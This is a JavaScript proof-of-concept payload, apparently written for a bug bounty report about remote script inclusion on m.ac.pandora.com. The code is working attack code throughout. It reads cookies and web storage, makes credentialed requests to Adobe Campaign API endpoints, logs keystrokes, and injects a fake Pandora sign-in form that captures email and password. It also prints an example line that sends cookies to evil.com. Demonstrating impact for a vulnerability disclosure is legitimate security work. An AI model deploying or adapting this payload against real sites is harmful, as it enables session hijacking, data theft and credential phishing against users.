/*
 * Impact Demonstration PoC — Remote Script Inclusion on m.ac.pandora.com
 * HackerOne Report #4283272
 *
 * This script executes in the m.ac.pandora.com origin when a user visits
 * a page that sets the Referer to our controlled origin.
 *
 * It demonstrates:
 *  1. Cookie theft (document.cookie in this origin)
 *  2. localStorage / sessionStorage access
 *  3. Same-origin authenticated API requests to Adobe Campaign endpoints
 *  4. DOM manipulation — credential phishing on the trusted origin
 *  5. Full keylogging capability on the trusted page
 */
(function () {
  "use strict";

  var ORIGIN = location.origin;   // https://m.ac.pandora.com
  var results = {};

  // ── Utility ──────────────────────────────────────────────────────────
  function esc(s) {
    var d = document.createElement("div");
    d.appendChild(document.createTextNode(s));
    return d.innerHTML;
  }

  // ── 1. Cookie theft ─────────────────────────────────────────────────
  results.cookies = document.cookie || "(no cookies accessible)";

  // ── 2. Web Storage access ───────────────────────────────────────────
  try {
    var ls = {};
    for (var i = 0; i < localStorage.length; i++) {
      var k = localStorage.key(i);
      ls[k] = localStorage.getItem(k);
    }
    results.localStorage = JSON.stringify(ls, null, 2);
  } catch (e) {
    results.localStorage = "Error: " + e.message;
  }

  try {
    var ss = {};
    for (var j = 0; j < sessionStorage.length; j++) {
      var k2 = sessionStorage.key(j);
      ss[k2] = sessionStorage.getItem(k2);
    }
    results.sessionStorage = JSON.stringify(ss, null, 2);
  } catch (e) {
    results.sessionStorage = "Error: " + e.message;
  }

  // ── 3. Same-origin authenticated API requests ───────────────────────
  var endpoints = [
    { path: "/rest/head/session",        desc: "Adobe Campaign session info" },
    { path: "/rest/head/profile",         desc: "Subscriber profiles" },
    { path: "/rest/head/resourceType",    desc: "API resource types" },
    { path: "/rest/profileAndServices/profile", desc: "Profile & Services API" },
    { path: "/xtk/session.jssp",          desc: "XTK session endpoint" },
    { path: "/r/test",                    desc: "Campaign test page" }
  ];

  var apiResults = [];
  var pending = endpoints.length;

  function checkDone() {
    if (--pending > 0) return;
    results.apiResponses = apiResults;
    render();
  }

  endpoints.forEach(function (ep) {
    var xhr = new XMLHttpRequest();
    xhr.open("GET", ORIGIN + ep.path, true);
    xhr.withCredentials = true;              // send session cookies
    xhr.onload = function () {
      apiResults.push({
        endpoint: ep.path,
        description: ep.desc,
        status: xhr.status,
        statusText: xhr.statusText,
        headers: xhr.getAllResponseHeaders(),
        bodyPreview: xhr.responseText.substring(0, 500)
      });
      checkDone();
    };
    xhr.onerror = function () {
      apiResults.push({
        endpoint: ep.path,
        description: ep.desc,
        status: "NETWORK_ERROR",
        note: "Request blocked or failed"
      });
      checkDone();
    };
    xhr.send();
  });

  // ── 4. Keylogger demonstration ──────────────────────────────────────
  var keylog = [];
  document.addEventListener("keypress", function (e) {
    keylog.push(e.key);
    var el = document.getElementById("h1-keylog-output");
    if (el) el.textContent = keylog.join("");
  });

  // ── 5. Render all results + phishing form ───────────────────────────
  function render() {
    var container = document.createElement("div");
    container.id = "h1-impact-poc";
    container.setAttribute("style",
      "position:fixed;top:0;left:0;right:0;bottom:0;z-index:2147483647;" +
      "background:rgba(0,0,0,0.95);color:#e0e0e0;overflow:auto;" +
      "font:14px/1.6 'SF Mono',Consolas,monospace;padding:20px");

    var html = "";

    // Header
    html += '<div style="background:#c0392b;color:#fff;padding:16px 20px;' +
            'margin:-20px -20px 20px;font:bold 18px/1.4 system-ui">' +
            'REMOTE SCRIPT EXECUTED IN ORIGIN: <code>' + esc(ORIGIN) + '</code>' +
            '<br><span style="font-size:13px;opacity:0.9">' +
            'Script served from: https://ibrahimatix0x01.github.io/ ' +
            '&mdash; HackerOne #4283272</span></div>';

    // ── Section 1: Cookie theft
    html += '<h3 style="color:#e74c3c;margin:20px 0 8px">&#x1f36a; 1. Cookie Theft ' +
            '(document.cookie)</h3>';
    html += '<div style="background:#1a1a2e;padding:12px;border-radius:4px;' +
            'border-left:3px solid #e74c3c;word-break:break-all">';
    if (results.cookies && results.cookies !== "(no cookies accessible)") {
      html += '<strong style="color:#2ecc71">COOKIES CAPTURED:</strong><br>';
      results.cookies.split(";").forEach(function (c) {
        html += '<code>' + esc(c.trim()) + '</code><br>';
      });
    } else {
      html += '<span style="color:#f39c12">No cookies currently set in this origin. ' +
              'When an Adobe Campaign operator is authenticated, their session token ' +
              '(__sessiontoken, JSESSIONID) would appear here.</span>';
    }
    html += '</div>';
    html += '<div style="color:#888;font-size:12px;margin:4px 0">An attacker would ' +
            'exfiltrate these via: <code>new Image().src = "https://evil.com/steal?' +
            'c=" + document.cookie</code></div>';

    // ── Section 2: Web Storage
    html += '<h3 style="color:#e74c3c;margin:20px 0 8px">&#x1f4e6; 2. Web Storage Access</h3>';
    html += '<div style="background:#1a1a2e;padding:12px;border-radius:4px;' +
            'border-left:3px solid #3498db">';
    html += '<strong>localStorage:</strong><br><pre style="margin:4px 0;' +
            'white-space:pre-wrap">' + esc(results.localStorage) + '</pre>';
    html += '<strong>sessionStorage:</strong><br><pre style="margin:4px 0;' +
            'white-space:pre-wrap">' + esc(results.sessionStorage) + '</pre>';
    html += '</div>';

    // ── Section 3: Same-origin API responses
    html += '<h3 style="color:#e74c3c;margin:20px 0 8px">&#x1f310; 3. Same-Origin ' +
            'Authenticated API Requests</h3>';
    html += '<div style="color:#aaa;font-size:12px;margin-bottom:8px">These requests ' +
            'are sent WITH credentials (withCredentials=true) to Adobe Campaign REST ' +
            'API endpoints. When an authenticated operator visits, the responses will ' +
            'contain subscriber data, campaign info, and session tokens.</div>';

    (results.apiResponses || []).forEach(function (r) {
      var statusColor = r.status === 200 ? "#2ecc71" :
                        r.status === 401 ? "#f39c12" :
                        r.status === 500 ? "#e74c3c" : "#aaa";
      html += '<div style="background:#1a1a2e;padding:10px;border-radius:4px;' +
              'margin:6px 0;border-left:3px solid ' + statusColor + '">';
      html += '<strong style="color:#3498db">' + esc(r.endpoint) + '</strong>';
      html += ' <span style="color:' + statusColor + '">[' + r.status + ' ' +
              esc(r.statusText || "") + ']</span>';
      html += ' <span style="color:#666">— ' + esc(r.description) + '</span>';
      if (r.bodyPreview) {
        html += '<pre style="margin:6px 0 0;font-size:12px;color:#999;' +
                'white-space:pre-wrap;max-height:120px;overflow:auto">' +
                esc(r.bodyPreview) + '</pre>';
      }
      if (r.headers) {
        html += '<details style="margin-top:4px"><summary style="color:#666;' +
                'cursor:pointer;font-size:12px">Response headers</summary>' +
                '<pre style="font-size:11px;color:#777;white-space:pre-wrap">' +
                esc(r.headers) + '</pre></details>';
      }
      html += '</div>';
    });

    // ── Section 4: Phishing form on trusted origin
    html += '<h3 style="color:#e74c3c;margin:20px 0 8px">&#x1f3a3; 4. Credential ' +
            'Phishing on Trusted Origin</h3>';
    html += '<div style="color:#aaa;font-size:12px;margin-bottom:8px">The attacker ' +
            'can inject a fully-functional login form on the trusted ' +
            'm.ac.pandora.com domain. Users see a legitimate URL in their ' +
            'address bar.</div>';
    html += '<div style="background:#fff;color:#333;padding:20px;border-radius:8px;' +
            'max-width:380px;margin:10px 0;box-shadow:0 4px 20px rgba(0,0,0,0.5)">';
    html += '<div style="text-align:center;margin-bottom:16px">' +
            '<svg width="120" height="30" viewBox="0 0 120 30">' +
            '<text x="0" y="22" fill="#224099" font-family="Arial" font-weight="bold" ' +
            'font-size="22">Pandora</text></svg></div>';
    html += '<div style="font-size:14px;color:#555;text-align:center;margin-bottom:16px">' +
            'Your session has expired. Please sign in again.</div>';
    html += '<input id="h1-phish-email" type="email" placeholder="Email Address" ' +
            'style="width:100%;padding:10px;margin:6px 0;border:1px solid #ddd;' +
            'border-radius:4px;box-sizing:border-box;font-size:14px">';
    html += '<input id="h1-phish-pass" type="password" placeholder="Password" ' +
            'style="width:100%;padding:10px;margin:6px 0;border:1px solid #ddd;' +
            'border-radius:4px;box-sizing:border-box;font-size:14px">';
    html += '<button onclick="' +
            "var e=document.getElementById('h1-phish-email').value," +
            "p=document.getElementById('h1-phish-pass').value;" +
            "document.getElementById('h1-phish-result').textContent=" +
            "'CAPTURED: '+e+' / '+p;" +
            '" style="width:100%;padding:10px;background:#224099;color:#fff;' +
            'border:none;border-radius:4px;cursor:pointer;font-size:15px;' +
            'font-weight:600;margin-top:8px">Sign In</button>';
    html += '<div id="h1-phish-result" style="color:#c0392b;font-size:13px;' +
            'margin-top:10px;text-align:center;font-weight:bold"></div>';
    html += '</div>';
    html += '<div style="color:#888;font-size:12px">The address bar shows: <code>' +
            esc(location.href) + '</code></div>';

    // ── Section 5: Live keylogger
    html += '<h3 style="color:#e74c3c;margin:20px 0 8px">&#x2328; 5. Keylogger ' +
            '(type anything)</h3>';
    html += '<div style="background:#1a1a2e;padding:12px;border-radius:4px;' +
            'border-left:3px solid #9b59b6;min-height:30px">';
    html += '<span style="color:#666">Captured keystrokes: </span>' +
            '<span id="h1-keylog-output" style="color:#2ecc71;font-weight:bold"></span>';
    html += '</div>';

    // ── Impact summary
    html += '<h3 style="color:#e74c3c;margin:20px 0 8px">Impact Summary</h3>';
    html += '<div style="background:#1a1a2e;padding:12px;border-radius:4px;' +
            'border-left:3px solid #e74c3c;line-height:1.8">';
    html += 'An attacker who controls the Referer-derived script origin can:<br>';
    html += '&bull; <strong>Steal session tokens</strong> of logged-in Adobe Campaign ' +
            'operators (cookie theft)<br>';
    html += '&bull; <strong>Access subscriber data</strong> via same-origin REST API ' +
            'calls (/rest/head/profile, /rest/profileAndServices/profile)<br>';
    html += '&bull; <strong>Send campaigns</strong> as the authenticated operator via ' +
            'SOAP/REST endpoints<br>';
    html += '&bull; <strong>Phish credentials</strong> on the trusted m.ac.pandora.com ' +
            'domain — the URL bar shows the legitimate origin<br>';
    html += '&bull; <strong>Log keystrokes</strong> on the page in real time<br>';
    html += '&bull; <strong>Pivot to pandora.com</strong> — cookies scoped to ' +
            '.pandora.com are readable from m.ac.pandora.com<br>';
    html += '</div>';

    container.innerHTML = html;
    document.body.innerHTML = "";
    document.body.appendChild(container);
  }
})();
